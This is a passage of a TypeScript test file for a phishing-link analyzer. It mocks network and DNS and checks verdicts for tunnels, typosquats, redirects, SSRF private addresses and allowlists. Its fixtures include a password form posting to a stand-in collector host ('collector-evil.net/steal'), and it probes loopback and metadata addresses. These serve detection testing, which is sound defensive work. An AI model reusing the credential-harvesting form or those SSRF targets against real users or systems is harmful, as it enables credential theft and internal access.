/* ================================================================
   PhishGuard analyzer — quick offline tests.
   Mocks `fetch` and DNS so no network is required. Run with:
     node --experimental-strip-types src/lib/phishing.tests.ts

   Live-looking URLs (chatgpt.com, example.com, www.google.com, the
   youtu.be share link) are used as INPUTS ONLY. Every response is
   produced by an in-memory mock and every verdict is derived from that
   mock response — none of them is assumed safe or dangerous up front.
   ================================================================ */

import * as helpers from "./phishing.helpers.ts";
import type { AnalyzeDeps, FetchDiagnostic } from "./phishing.helpers.ts";

/* Mirror of the helper contract. Declared locally so this suite still
   loads (and reports precise failures) while the helper is being updated. */
type RedirectClassification =
  | "success"
  | "redirect"
  | "forbidden"
  | "bot_protection"
  | "captcha"
  | "rate_limited"
  | "network_error"
  | "timeout"
  | "tls_error"
  | "server_error"
  | "not_found"
  | "blocked";

interface RedirectHop {
  url: string;
  status: number | null;
  classification: RedirectClassification;
  method: "HEAD" | "GET";
}

interface RedirectVerification {
  completed: boolean;
  finalUrl: string | null;
  hopCount: number;
  loopDetected: boolean;
  limitReached: boolean;
  ssrfBlocked: boolean;
  reason: string;
  hops: RedirectHop[];
  chain: string[];
}

type VerificationStatus =
  | "Verified"
  | "Clean"
  | "Malicious"
  | "Suspicious"
  | "Inconclusive"
  | "Not configured"
  | "Access restricted"
  | "Verification incomplete";

const {
  normalizeUrl,
  recognizeYouTubeUrl,
  runAnalysis,
  fetchPage,
  checkGoogleSafeBrowsing,
  checkVirusTotal,
  checkUrlhaus,
  isPrivateIp,
  verifyRedirects,
} = helpers as typeof helpers & {
  verifyRedirects?: (
    fetchImpl: typeof fetch,
    url: string,
    deps?: AnalyzeDeps,
  ) => Promise<RedirectVerification>;
};

// ── Mock fetch ──
const realFetch = globalThis.fetch;

function jsonResponse(body: any, ok = true) {
  return {
    ok,
    status: ok ? 200 : 500,
    headers: new Headers({ "content-type": "application/json" }),
    async json() {
      return body;
    },
    async arrayBuffer() {
      return new ArrayBuffer(0);
    },
    get body() {
      return null;
    },
  } as unknown as Response;
}

function jsonWithStatus(body: unknown, status: number): Response {
  return new Response(JSON.stringify(body), {
    status,
    headers: { "content-type": "application/json" },
  });
}

function timeoutError() {
  const e = new Error("fetch timed out") as Error & { name: string };
  e.name = "AbortError";
  return e;
}

function tlsError() {
  const e = new Error("certificate verify failed") as Error & { code: string };
  e.code = "ERR_TLS_CERT_ALTNAME_INVALID";
  return e;
}

// Response-like object carrying real page HTML, so inspectPage can parse forms.
function htmlResponse(
  html: string,
  url: string,
  status = 200,
  location: string | null = null,
) {
  const headers = new Headers({ "content-type": "text/html; charset=utf-8" });
  if (location) headers.set("location", location);
  return {
    ok: status >= 200 && status < 300,
    status,
    headers,
    url,
    async json() {
      return {};
    },
    async arrayBuffer() {
      return new ArrayBuffer(0);
    },
    get body() {
      const encoded = new TextEncoder().encode(html);
      return new ReadableStream({
        start(controller) {
          controller.enqueue(encoded);
          controller.close();
        },
      });
    },
  } as unknown as Response;
}

/** Small helper used by every check detail / explanation to catch leaks. */
function secretLeaks(value: {
  explanation?: string;
  checks?: Array<{ detail?: string }>;
  detail?: string;
}): string[] {
  const parts = [value.explanation ?? "", value.detail ?? ""];
  for (const check of value.checks ?? []) parts.push(check.detail ?? "");
  // "no Auth-Key configured" / "no API key configured" are human-readable
  // NOT-CONFIGURED notices, not leaked credentials. Everything else that
  // mentions a header name or the test key value is a leak.
  const text = parts
    .join(" | ")
    .replace(/no Auth-Key configured/gi, "")
    .replace(/no API key configured/gi, "");
  return ["testkey", "x-apikey", "Auth-Key"].filter((marker) =>
    new RegExp(marker, "i").test(text),
  );
}

/** Accept both the new `threatScore` and a legacy `riskScore` field. */
function scoreOf(result: any): number {
  const value = result?.threatScore ?? result?.riskScore ?? 0;
  return typeof value === "number" && Number.isFinite(value) ? value : 0;
}

function signalsOf(result: any): string[] {
  if (Array.isArray(result?.threatSignals)) return result.threatSignals;
  if (Array.isArray(result?.contributingSignals)) return result.contributingSignals;
  return [];
}

function redirectDetail(result: any): string {
  const check = (result?.checks ?? []).find(
    (c: { name?: string }) => c.name === "Redirect assessment",
  );
  return check?.detail ?? "";
}

/** Universal invariants that must hold for every AnalysisResult. */
function universalProblems(result: any): string[] {
  const problems: string[] = [];
  if (/Pending verification/i.test(redirectDetail(result))) {
    problems.push('"Redirect assessment" still says "Pending verification"');
  }
  const leaks = secretLeaks(result);
  if (leaks.length > 0) problems.push(`secret material leaked: ${leaks.join(", ")}`);
  if (
    signalsOf(result).some((s) =>
      /incomplete verification[^\n]*\(\+\s*20\)/i.test(s),
    )
  ) {
    problems.push("+20 incomplete-verification signal is still present");
  }
  return problems;
}

const bareHost = (host: string) => host.replace(/^www\./, "");

function makeDns(mode: "ok" | "nxdomain" | "timeout") {
  const resolve = (_host: string, _type: string) => {
    if (mode === "timeout") {
      const e = new Error("DNS timeout") as Error & { code: string };
      e.code = "ETIMEDOUT";
      return Promise.reject(e);
    }
    if (mode === "nxdomain") {
      const e = new Error("NXDOMAIN") as Error & { code: string };
      e.code = "ENOTFOUND";
      return Promise.reject(e);
    }
    return Promise.resolve(_host === "localhost" ? ["127.0.0.1"] : ["93.184.216.34"]);
  };
  return {
    resolve,
    resolve4: (host: string) => resolve(host, "A"),
    resolve6: () => Promise.resolve([]),
  } as unknown as typeof import("node:dns/promises");
}

let pageFetchCallCount = 0;

function makeFetch(
  env: Record<string, string | undefined>,
  opts: {
    html?: string;
    status?: number;
    redirectTo?: string;
    redirects?: Record<string, string>;
    htmlForAnyHost?: boolean;
    headFails?: boolean;
    pageHost?: string;
  } = {},
): (url: string, init?: any) => Promise<Response> {
  return async (url: string, _init?: any): Promise<Response> => {
    // Reputation APIs
    if (url.includes("safebrowsing.googleapis.com")) {
      const key = env.GOOGLE_SAFE_BROWSING_API_KEY;
      if (!key) {
        // No key -> checkGoogleSafeBrowsing short-circuits without fetch,
        // but respond anyway if reached.
        return jsonResponse({ matches: [] });
      }
      return jsonResponse({ matches: [] }); // clean
    }
    if (url.includes("urlhaus-api.abuse.ch")) {
      return jsonResponse({ query_status: "ok", blacklist: null });
    }
    if (url.includes("virustotal.com")) {
      return jsonResponse({
        data: { attributes: { last_analysis_stats: { malicious: 0, suspicious: 0 } } },
      });
    }

    // Live page fetch: serve configured HTML / redirect when present.
    let host = "";
    try {
      host = new URL(url).hostname.toLowerCase();
    } catch {
      /* ignore */
    }
    const redirectTo = opts.redirects?.[host] ??
      (opts.redirectTo && opts.pageHost === host ? opts.redirectTo : undefined);
    if (redirectTo) {
      return htmlResponse("", url, 302, redirectTo);
    }
    if (opts.headFails && _init?.method === "HEAD") {
      throw new Error("HEAD is not supported");
    }
    if (
      opts.html &&
      opts.pageHost &&
      (bareHost(host) === bareHost(opts.pageHost) || opts.htmlForAnyHost)
    ) {
      return htmlResponse(opts.html, url);
    }

    // Default: live page fetch times out (reproduces the jw.org scenario).
    if (opts.status) {
      pageFetchCallCount += 1;
      return htmlResponse(opts.html ?? "", url, opts.status);
    }
    pageFetchCallCount += 1;
    throw timeoutError();
  };
}

// ── Scenarios ──
interface Scenario {
  name: string;
  url: string;
  env: Record<string, string | undefined>;
  dns: "ok" | "nxdomain" | "timeout";
  expected: string;
  page?: {
    html?: string;
    status?: number;
    redirectTo?: string;
    redirects?: Record<string, string>;
    htmlForAnyHost?: boolean;
    headFails?: boolean;
  };
  expectScore?: number;
  expectSignal?: string;
  expectNoSignal?: string;
  expectCheckDetail?: string;
  expectNoCheckDetail?: string;
  expectNoWarnCheck?: string;
  expectHostname?: string;
  expectClassification?: string;
  expectVideoId?: string;
  expectOriginalUrl?: string;
  expectVerdict?: "Safe" | "Low Risk" | "Suspicious" | "Dangerous" | "Inconclusive";
  expectVerificationStatus?: VerificationStatus;
  expectSignalCount?: number;
  expectRecommendedAction?: string;
  maxRedirects?: number;
  expectCheckDetails?: string[];
}

const scenarios: Scenario[] = [
  {
    name: "Unresolved temporary tunnel keeps the tunnel signal only",
    url: "https://paper-acute-watt-davidson.trycloudflare.com/",
    dns: "nxdomain",
    env: {},
    expected: "Inconclusive — NXDOMAIN with tunnel signal only",
    expectScore: 18,
    expectVerdict: "Inconclusive",
    expectSignal: "Temporary Cloudflare Tunnel",
    expectNoSignal: "Hostname structure",
    expectSignalCount: 1,
    expectRecommendedAction:
      "This link is inactive. Temporary tunnel links are often used in short-lived phishing campaigns. If you received it unexpectedly, do not try to open it later and report the sender.",
    expectVerificationStatus: "Verification incomplete",
    expectCheckDetails: [
      "DNS returned NXDOMAIN",
      "may be expired or temporarily unresolved",
    ],
  },
  {
    name: "Resolved tunnel with a cross-site password form scores higher",
    url: "https://paper-acute-watt-davidson.trycloudflare.com/login",
    dns: "ok",
    env: { GOOGLE_SAFE_BROWSING_API_KEY: "testkey" },
    expected: "Suspicious — tunnel plus cross-site credential form",
    expectScore: 78,
    expectVerdict: "Suspicious",
    expectSignal: "Password form submits to a different site",
    expectNoSignal: "Hostname structure",
    page: {
      html: `<form action="https://collector-evil.net/steal" method="post">
        <input type="password" name="password">
      </form>`,
    },
    expectCheckDetail: "Password form submits to a different site.",
  },
  {
    name: "Normal multiword subdomain on an unknown domain still scores as before",
    url: "https://paper-acute-watt-davidson.example.com/",
    dns: "ok",
    env: {},
    expected: "Inconclusive — generated subdomain structure is still scored on unknown domains",
    expectScore: 20,
    expectVerdict: "Inconclusive",
    expectSignal: "multiword generated-looking subdomain slug",
    expectNoSignal: "Temporary Cloudflare Tunnel",
    expectSignalCount: 1,
  },
  {
    name: "Legitimate Cloudflare tunnel is a caution indicator, not malicious",
    url: "https://demo.trycloudflare.com/",
    dns: "ok",
    env: {},
    expected: "Inconclusive — tunnel hosting alone does not confirm phishing",
    expectScore: 18,
    expectSignal: "Temporary Cloudflare Tunnel",
    expectVerificationStatus: "Verification incomplete",
    expectNoSignal: "Confirmed malicious reputation",
  },
  {
    name: "User-controlled free hosting receives a limited infrastructure signal",
    url: "https://portfolio.github.io/",
    dns: "ok",
    env: {},
    expected: "Inconclusive — user-controlled hosting is not malicious by itself",
    expectScore: 8,
    expectSignal: "user-controlled free hosting infrastructure",
  },
  {
    name: "Dynamic DNS is identified without being labeled malicious",
    url: "https://home-lab.duckdns.org/",
    dns: "ok",
    env: {},
    expected: "Inconclusive — dynamic DNS is not proof of phishing",
    expectScore: 12,
    expectSignal: "dynamic DNS infrastructure",
  },
  {
    name: "Excessive subdomain depth is retained as a low-confidence signal",
    url: "https://a.b.c.d.e.example.com/",
    dns: "ok",
    env: {},
    expected: "Inconclusive — unusual subdomain structure needs verification",
    expectScore: 10,
    expectSignal: "excessive subdomain depth",
  },
  {
    name: "Punycode hostname is flagged without claiming confirmed phishing",
    url: "https://xn--pple-43d.com/",
    dns: "nxdomain",
    env: {},
    expected: "Inconclusive — punycode is a characteristic, not proof",
    expectScore: 30,
    expectSignal: "punycode",
    expectVerificationStatus: "Suspicious",
  },
  {
    name: "URL shortener with credential wording is not treated as clean",
    url: "https://bit.ly/secure-login",
    dns: "ok",
    env: {},
    expected: "Inconclusive — shortener and credential wording need verification",
    expectScore: 28,
    expectSignal: "shortening service",
    expectCheckDetails: ["login/verify/password language", "destination must be verified"],
  },
  {
    name: "Expired brand-impersonation URL retains evidence after NXDOMAIN",
    url: "https://paypa1-login.com/account",
    dns: "nxdomain",
    env: {},
    expected: "Suspicious — NXDOMAIN with brand and credential indicators",
    expectScore: 60,
    expectSignal: "Hostname contains \"paypal\"",
    expectVerificationStatus: "Suspicious",
    expectCheckDetails: ["Detected: Hostname contains", "paypa1-login.com"],
  },
  {
    name: "YouTube short URL with share query parameters",
    url: "https://youtu.be/dktthMkQF-Q?si=Fj4tJ-xBlEfr2ieb#t=10",
    dns: "ok",
    env: {
      GOOGLE_SAFE_BROWSING_API_KEY: "testkey",
      VIRUSTOTAL_API_KEY: "testkey",
    },
    expected: "Inconclusive — provider clean result without a page fetch",
    expectCheckDetail: "VirusTotal: no detections",
    expectHostname: "youtu.be",
    expectClassification: "Recognized YouTube short link",
    expectVideoId: "dktthMkQF-Q",
    expectOriginalUrl: "https://youtu.be/dktthMkQF-Q?si=Fj4tJ-xBlEfr2ieb#t=10",
    // No risk signals -> no +20 for unverified page.
    expectScore: 0,
    expectCheckDetails: ["Request timed out."],
    expectNoCheckDetail: "Pending verification",
  },
  {
    name: "Legitimate site whose fetch times out (the reported bug)",
    url: "jw.org",
    dns: "ok",
    env: { GOOGLE_SAFE_BROWSING_API_KEY: "testkey" },
    expected: "Safe — Known site, score capped at 15/100 (timeout adds no risk)",
    expectScore: 0,
  },
  {
    name: "Google (allowlisted)",
    url: "https://google.com",
    dns: "ok",
    env: { GOOGLE_SAFE_BROWSING_API_KEY: "testkey" },
    expected: "Safe — Known site",
    expectScore: 0,
    expectCheckDetail: "Recognized domain. No reputation threats detected in the checks performed. Page verification is incomplete.",
  },
  {
    name: "chatgpt.com with mocked 403 and clean reputation",
    url: "https://chatgpt.com/",
    dns: "ok",
    env: {
      GOOGLE_SAFE_BROWSING_API_KEY: "testkey",
      URLHAUS_API_KEY: "testkey",
      VIRUSTOTAL_API_KEY: "testkey",
    },
    page: { html: "", status: 403 },
    expected: "Safe — Known site",
    expectScore: 0,
    expectCheckDetail: "Recognized domain. No reputation threats detected in the checks performed. Page verification is incomplete.",
  },
  {
    name: "unknown domain with mocked 403 and clean reputation",
    url: "https://unknown-blocked.example.net/",
    dns: "ok",
    env: {
      GOOGLE_SAFE_BROWSING_API_KEY: "testkey",
      URLHAUS_API_KEY: "testkey",
      VIRUSTOTAL_API_KEY: "testkey",
    },
    page: { html: "", status: 403 },
    expected: "Inconclusive — page not checked",
    expectScore: 0,
    expectCheckDetail: "No risk signals found in URL, DNS and reputation checks. Page content could not be checked.",
  },
  {
    name: "Typosquat / brand-impersonation domain",
    url: "http://paypa1-login.com",
    dns: "ok",
    env: { GOOGLE_SAFE_BROWSING_API_KEY: "testkey" },
    expected: "Suspicious — brand 'paypal' in non-brand domain + login keyword (~60/100)",
    expectScore: 60,
  },
  {
    name: "Raw IP address URL + login keyword → Suspicious",
    url: "http://192.168.1.1/login",
    dns: "ok",
    env: { GOOGLE_SAFE_BROWSING_API_KEY: "testkey" },
    expected: "Suspicious — IP host (+40) + login keyword (+20) = 60/100",
    expectScore: 60,
  },
  {
    name: "nmap.gov.ng — DNS and clean reputation do not verify page safety",
    url: "https://nmap.gov.ng",
    dns: "ok",
    env: { GOOGLE_SAFE_BROWSING_API_KEY: "testkey" },
    expected: "Inconclusive — live page not verified",
    expectScore: 0,
  },
  {
    name: "jw.org.evil.com — clean reputation does not verify page safety",
    url: "https://jw.org.evil.com",
    dns: "ok",
    env: { GOOGLE_SAFE_BROWSING_API_KEY: "testkey" },
    expected: "Inconclusive — not a trusted allowlist match",
    expectScore: 0,
  },
  {
    name: "Fetch times out but DNS resolves + Safe Browsing clean → Inconclusive",
    url: "https://example.com",
    dns: "ok",
    env: { GOOGLE_SAFE_BROWSING_API_KEY: "testkey" },
    expected: "Inconclusive — available Safe Browsing does not verify the live page",
    expectScore: 0,
  },
  {
    name: "Nonexistent domain, no reputation data",
    url: "https://this-domain-does-not-exist-abc123xyz.com",
    dns: "nxdomain",
    env: {},
    expected: "Inconclusive — no page content and no reputation data available",
    expectScore: 0,
  },
  {
    name: "Random-looking nonexistent domain records a hostname signal but stays inconclusive",
    url: "https://k9x4m2q7v8z3.com/",
    dns: "nxdomain",
    env: {},
    expected: "Inconclusive — random-looking hostname is not proof of phishing",
    expectScore: 20,
    expectSignal: "high-entropy hostname label",
  },
  {
    name: "jb.orj — invalid TLD not in public suffix list → Inconclusive",
    url: "http://jb.orj",
    dns: "ok",
    env: {},
    expected: "Inconclusive — domain does not exist",
    expectScore: 0,
  },
  {
    name: "jew.orj — invalid TLD not in public suffix list → Inconclusive",
    url: "http://jew.orj",
    dns: "ok",
    env: {},
    expected: "Inconclusive — domain does not exist",
    expectScore: 0,
  },
  {
    name: "jwo.org — real typosquat (distance 1, same TLD, longer brand) → Suspicious",
    url: "http://jwo.org",
    dns: "ok",
    env: {},
    expected: "Suspicious",
    expectScore: 60,
    expectSignal: "Typosquatting",
  },
  {
    name: "ow.org — same-length brand swap, not flagged",
    url: "http://ow.org",
    dns: "ok",
    env: {},
    expected: "Inconclusive — not flagged as typosquat",
    expectScore: 0,
  },
  {
    name: "DNS timeout on typosquat domain → still flagged (not Inconclusive)",
    url: "http://jwo.org",
    dns: "timeout",
    env: {},
    expected: "Suspicious",
    expectScore: 60,
    expectSignal: "Typosquatting",
  },
  {
    name: "DNS timeout on ordinary domain is not reported as NXDOMAIN",
    url: "https://example.net",
    dns: "timeout",
    env: {},
    expected: "Inconclusive — DNS lookup unavailable",
    expectCheckDetail: "DNS lookup unavailable",
    expectScore: 0,
  },
  {
    name: "Google homepage: search + newsletter forms only → 0 credential points",
    url: "https://google.com",
    dns: "ok",
    env: { GOOGLE_SAFE_BROWSING_API_KEY: "testkey" },
    expected: "Safe — search box is not a credential form",
    page: {
      html: `<html><body>
        <form action="/search" method="get">
          <input type="search" name="q" placeholder="Search">
          <input type="text" name="query" placeholder="Search the web">
        </form>
        <form action="/newsletter" method="post">
          <input type="text" name="email" placeholder="Your email">
          <button>Subscribe</button>
        </form>
      </body></html>`,
    },
    expectScore: 0,
    expectNoSignal: "Password form",
    expectNoWarnCheck: "Credential form",
  },
  {
    name: "Password form posting to another registrable domain → strong points",
    url: "https://login-example.com",
    dns: "ok",
    env: { GOOGLE_SAFE_BROWSING_API_KEY: "testkey" },
    expected: "Suspicious — password form posts to a different site",
    page: {
      html: `<form action="https://collector-evil.net/steal" method="post">
        <input type="password" name="password">
      </form>`,
    },
    expectSignal: "Password form submits to a different site",
    expectScore: 60,
  },
  {
    name: "Same-domain login form → not flagged on its own",
    url: "https://example.com/login",
    dns: "ok",
    env: { GOOGLE_SAFE_BROWSING_API_KEY: "testkey" },
    expected: "Safe — normal same-site login form adds no credential points",
    page: {
      html: `<form action="/session" method="post">
        <input type="password" name="password" autocomplete="current-password">
      </form>`,
    },
    expectNoSignal: "Password form",
    expectNoWarnCheck: "Credential form",
  },
  {
    name: "Password form with action='' and action='/login' → same site, not different-site",
    url: "https://example.com/login",
    dns: "ok",
    env: { GOOGLE_SAFE_BROWSING_API_KEY: "testkey" },
    expected: "Safe — empty and relative actions stay on the same site",
    page: {
      html: `<form action="" method="post"><input type="password" name="password"></form>
             <form action="/login" method="post"><input id="pwd" type="text"></form>`,
    },
    expectNoSignal: "Password form submits to a different site",
    expectNoWarnCheck: "Credential form",
  },
  {
    name: "javascript: action + malformed HTML form → no throw, no different-site flag",
    url: "https://example.com",
    dns: "ok",
    env: { GOOGLE_SAFE_BROWSING_API_KEY: "testkey" },
    expected: "Safe — javascript: action and broken form must not throw",
    page: {
      html: `<form action="javascript:void(0)"><input type="password" name="password">
             <form action="::not a url::" method="post">
               <input type="password" name=password autocomplete=new-password>
               <input type="search" name="q"
             </form>`,
    },
    expectNoSignal: "Password form submits to a different site",
    expectScore: 0,
  },
  {
    name: "google.com → www.google.com redirect labeled same site",
    url: "https://google.com",
    dns: "ok",
    env: { GOOGLE_SAFE_BROWSING_API_KEY: "testkey" },
    expected: "Safe — same-site redirect",
    page: {
      redirectTo: "https://www.google.com/",
      html: `<form action="/search"><input type="search" name="q"></form>`,
    },
    expectCheckDetail: "Redirected to www.google.com (same site)",
    expectNoCheckDetail: "Cross-domain redirect",
    expectScore: 0,
  },
  {
    name: "Redirect to loopback is blocked",
    url: "https://example.com",
    dns: "ok",
    env: {},
    expected: "Inconclusive — blocked redirect destination",
    page: { redirectTo: "http://localhost/admin" },
    expectCheckDetail: "prohibited private",
    expectScore: 0,
  },
  {
    name: "Redirect chain is recorded and followed",
    url: "https://example.com",
    dns: "ok",
    env: { GOOGLE_SAFE_BROWSING_API_KEY: "testkey" },
    expected: "Safe",
    page: {
      redirects: {
        "example.com": "https://middle.example.net/step",
        "middle.example.net": "https://destination.example.org/final",
      },
      html: "<html><body>Verified destination</body></html>",
      htmlForAnyHost: true,
    },
    expectCheckDetail: "Hops (3)",
    expectScore: 0,
  },
  {
    name: "HEAD failure falls back to controlled GET",
    url: "https://example.com",
    dns: "ok",
    env: { GOOGLE_SAFE_BROWSING_API_KEY: "testkey" },
    expected: "Safe",
    page: {
      html: "<html><body>GET response is available</body></html>",
      headFails: true,
    },
    expectScore: 0,
  },
  {
    name: "Redirect limit leaves long chain inconclusive",
    url: "https://example.com",
    dns: "ok",
    env: { GOOGLE_SAFE_BROWSING_API_KEY: "testkey" },
    expected: "Inconclusive — redirect chain could not be fully verified",
    maxRedirects: 1,
    page: {
      redirects: {
        "example.com": "https://middle.example.net/step",
        "middle.example.net": "https://destination.example.org/final",
      },
    },
    expectCheckDetail: "could not be fully verified",
    expectScore: 0,
  },
];

async function main() {
  let passed = 0;
  let failed = 0;

  const record = (ok: boolean, label: string, detail = "") => {
    if (ok) {
      passed++;
      console.log(`PASS  | ${label}`);
    } else {
      failed++;
      console.log(`FAIL  | ${label}${detail ? ` — ${detail}` : ""}`);
    }
  };

  const videoUrls = [
    "https://youtube.com/watch?v=dktthMkQF-Q",
    "https://www.youtube.com/watch?v=dktthMkQF-Q",
    "https://youtu.be/dktthMkQF-Q?si=Fj4tJ-xBlEfr2ieb",
    "https://youtube.com/shorts/dktthMkQF-Q",
    "https://youtube.com/embed/dktthMkQF-Q",
    "https://m.youtube.com/watch?v=dktthMkQF-Q",
  ];
  for (const [ip, expected] of [
    ["127.0.0.1", true],
    ["10.1.2.3", true],
    ["169.254.169.254", true],
    ["100.64.0.1", true],
    ["8.8.8.8", false],
    ["2606:4700:4700::1111", false],
    ["::1", true],
    ["2001:0::1", true],
    ["2002::1", true],
    ["3fff::1", true],
  ] as const) {
    record(isPrivateIp(ip) === expected, `SSRF IP classification: ${ip}`);
  }
  for (const url of videoUrls) {
    const parsed = recognizeYouTubeUrl(url);
    const normalized = normalizeUrl(url);
    const parsedUrl = new URL(url);
    record(
      parsed.videoId === "dktthMkQF-Q" &&
        normalized.host === parsedUrl.hostname &&
        normalized.url.includes(parsedUrl.search) &&
        normalized.url.includes(parsedUrl.hash),
      `YouTube URL parsing preserves host, query, and fragment: ${url}`,
    );
  }

  const ordinaryUrl = normalizeUrl("https://example.com/account/page?next=%2Fhome#details");
  record(
    ordinaryUrl.host === "example.com" &&
      new URL(ordinaryUrl.url).pathname === "/account/page" &&
      new URL(ordinaryUrl.url).searchParams.get("next") === "/home" &&
      new URL(ordinaryUrl.url).hash === "#details",
    "Standard URL parsing preserves hostname, path, query, and fragment",
  );

  for (const s of scenarios) {
    pageFetchCallCount = 0;
    let pageHost: string | undefined;
    try {
      const withScheme = s.url.includes("://") ? s.url : `https://${s.url}`;
      pageHost = new URL(withScheme).hostname.toLowerCase();
    } catch {
      pageHost = undefined;
    }
    globalThis.fetch = makeFetch(s.env, {
      html: s.page?.html,
      status: s.page?.status,
      redirectTo: s.page?.redirectTo,
      redirects: s.page?.redirects,
      htmlForAnyHost: s.page?.htmlForAnyHost,
      headFails: s.page?.headFails,
      pageHost,
    }) as typeof fetch;

    let result: Awaited<ReturnType<typeof runAnalysis>>;
    let err: any = null;
    try {
      result = await runAnalysis(s.url, {
        fetch: globalThis.fetch,
        env: s.env,
        dns: makeDns(s.dns),
        maxRedirects: s.maxRedirects,
      } as AnalyzeDeps);
    } catch (e) {
      err = e;
      result = null as any;
    }

    globalThis.fetch = realFetch;

    if (err !== null) {
      record(false, s.name, `threw ${err.message}`);
      console.log("");
      continue;
    }

    const verdictLine = `${result.verdict} (${scoreOf(result)}/100)`;
    const match =
      result.verdict === "Inconclusive"
        ? s.expected.includes("Inconclusive")
        : result.verdict === "Safe"
          ? s.expected.includes("Safe")
          : s.expected.includes("Suspicious") || s.expected.includes("Low Risk");

    const problems: string[] = [];
    if (!match) problems.push(`verdict ${result.verdict} not in "${s.expected}"`);
    if (s.expectVerdict && result.verdict !== s.expectVerdict) {
      problems.push(`verdict ${result.verdict}, expected ${s.expectVerdict}`);
    }
    if (s.expectSignalCount !== undefined && signalsOf(result).length !== s.expectSignalCount) {
      problems.push(
        `signal count ${signalsOf(result).length}, expected ${s.expectSignalCount}`,
      );
    }
    if (s.expectRecommendedAction && result.recommendedAction !== s.expectRecommendedAction) {
      problems.push(
        `recommendation ${result.recommendedAction}, expected ${s.expectRecommendedAction}`,
      );
    }
    if (s.expectHostname && result.hostname !== s.expectHostname) {
      problems.push(`hostname ${result.hostname}, expected ${s.expectHostname}`);
    }
    if (s.expectClassification && result.urlClassification !== s.expectClassification) {
      problems.push(`classification ${result.urlClassification}, expected ${s.expectClassification}`);
    }
    if (s.expectVideoId && result.videoId !== s.expectVideoId) {
      problems.push(`video ID ${result.videoId}, expected ${s.expectVideoId}`);
    }
    if (s.expectOriginalUrl && result.url !== s.expectOriginalUrl) {
      problems.push(`original URL ${result.url} was not preserved`);
    }
    if (s.expectVerificationStatus && result.verificationStatus !== s.expectVerificationStatus) {
      problems.push(
        `verification status ${result.verificationStatus}, expected ${s.expectVerificationStatus}`,
      );
    }
    const dnsClaim = `${result.explanation} ${result.checks.map((check) => check.detail).join(" ")}`.toLowerCase();
    if (result.dnsResolved === true && dnsClaim.includes("domain does not exist")) {
      problems.push("resolved hostname was reported as nonexistent");
    }
    if (s.expectScore !== undefined && scoreOf(result) !== s.expectScore) {
      problems.push(`threat score ${scoreOf(result)}, expected ${s.expectScore}`);
    }
    if (s.expectSignal && !signalsOf(result).some((x) => x.includes(s.expectSignal!))) {
      problems.push(`missing signal "${s.expectSignal}"`);
    }
    if (s.expectNoSignal && signalsOf(result).some((x) => x.includes(s.expectNoSignal!))) {
      problems.push(`unexpected signal "${s.expectNoSignal}"`);
    }
    const details = result.checks.map((c) => c.detail).join(" | ");
    for (const expectedDetail of s.expectCheckDetails ?? []) {
      if (!details.includes(expectedDetail)) {
        problems.push(`missing check detail "${expectedDetail}"`);
      }
    }
    const urlhausCheck = result.checks.find((check) => check.name === "URLhaus");
    const safeBrowsingCheck = result.checks.find((check) => check.name === "Google Safe Browsing");
    const virusTotalCheck = result.checks.find((check) => check.name === "VirusTotal");
    if (!s.env.URLHAUS_API_KEY && (
      urlhausCheck?.status !== "unavailable" ||
      !/no (?:auth-?key|api key) configured|not configured/i.test(urlhausCheck.detail)
    )) {
      problems.push("missing URLhaus NOT CONFIGURED status");
    }
    if (!s.env.GOOGLE_SAFE_BROWSING_API_KEY && (
      safeBrowsingCheck?.status !== "unavailable" ||
      !/no (?:api )?key configured|not configured/i.test(safeBrowsingCheck.detail)
    )) {
      problems.push("missing Safe Browsing NOT CONFIGURED status");
    }
    if (!s.env.VIRUSTOTAL_API_KEY && (
      virusTotalCheck?.status !== "unavailable" ||
      !/no (?:api )?key configured|not configured/i.test(virusTotalCheck.detail)
    )) {
      problems.push("missing VirusTotal NOT CONFIGURED status");
    }
    if (s.expectCheckDetail && !details.includes(s.expectCheckDetail)) {
      problems.push(`missing check detail "${s.expectCheckDetail}"`);
    }
    if (s.expectNoCheckDetail && details.includes(s.expectNoCheckDetail)) {
      problems.push(`unexpected check detail "${s.expectNoCheckDetail}"`);
    }
    if (s.expectNoWarnCheck && result.checks.some((c) => c.name === s.expectNoWarnCheck && c.status === "warn")) {
      problems.push(`unexpected warn check "${s.expectNoWarnCheck}"`);
    }
    problems.push(...universalProblems(result));

    record(problems.length === 0, s.name, problems.join("; "));
    if (problems.length === 0) {
      console.log(`        URL: ${s.url}`);
      console.log(`        => ${verdictLine}`);
      console.log(`        ${result.explanation}`);
    }
    console.log(`        checks: ${result.checks.map((c) => `${c.name}=${c.status}`).join(", ")}`);
    console.log(`        signals: ${signalsOf(result).join(" | ") || "(none)"}`);
    console.log("");
  }

  console.log("\n=== Allowlist precision (offline) ===");
  for (const [hostname, expected] of [
    ["chatgpt.com", true],
    ["www.chatgpt.com", true],
    ["chatgpt.com.evil.com", false],
    ["notchatgpt.com", false],
    ["sites.google.com", false],
  ] as const) {
    const actuallyAllowed = helpers.isAllowlisted(hostname);
    record(actuallyAllowed === expected, `allowlisted registrable domain: ${hostname}`, `got ${actuallyAllowed}, expected ${expected}`);
  }

  console.log("\n=== Live fetch classification and SSRF (offline) ===");
  const publicDns = {
    resolve4: async (host: string) => (host === "private.test" ? ["127.0.0.1"] : ["93.184.216.34"]),
    resolve6: async () => [] as string[],
  } as unknown as typeof import("node:dns/promises");
  const emptyDns = {
    resolve4: async () => [] as string[],
    resolve6: async () => [] as string[],
  } as unknown as typeof import("node:dns/promises");

  const statusFetch = (status: number, location?: string) =>
    (async (_input: RequestInfo | URL, init: RequestInit = {}) => {
      const headers = new Headers();
      if (location) headers.set("location", location);
      return new Response(init.method === "HEAD" ? null : "<html><body>ok</body></html>", { status, headers });
    }) as typeof fetch;

  const chainFetch = (async (input: RequestInfo | URL) => {
    const target = typeof input === "string" ? input : input instanceof URL ? input.href : input.url;
    if (new URL(target).hostname === "chatgpt.com") {
      return new Response(null, { status: 302, headers: { location: "https://example.com/" } });
    }
    return new Response("<html><body>ok</body></html>", { status: 200 });
  }) as typeof fetch;

  const fetchCases: Array<{
    name: string;
    url: string;
    fetchImpl: typeof fetch;
    dns?: AnalyzeDeps["dns"];
    expected: Partial<{ statusClass: string; failureKind: string; ok: boolean; ssrfBlocked: boolean; redirects: number }>;
  }> = [
    { name: "200 success", url: "https://chatgpt.com/", fetchImpl: statusFetch(200), expected: { statusClass: "success", ok: true } },
    { name: "302 followed", url: "https://chatgpt.com/", fetchImpl: chainFetch, expected: { statusClass: "success", ok: true, redirects: 1 } },
    { name: "403 forbidden is not malicious", url: "https://chatgpt.com/", fetchImpl: statusFetch(403), expected: { statusClass: "forbidden", failureKind: "blocked", ok: false } },
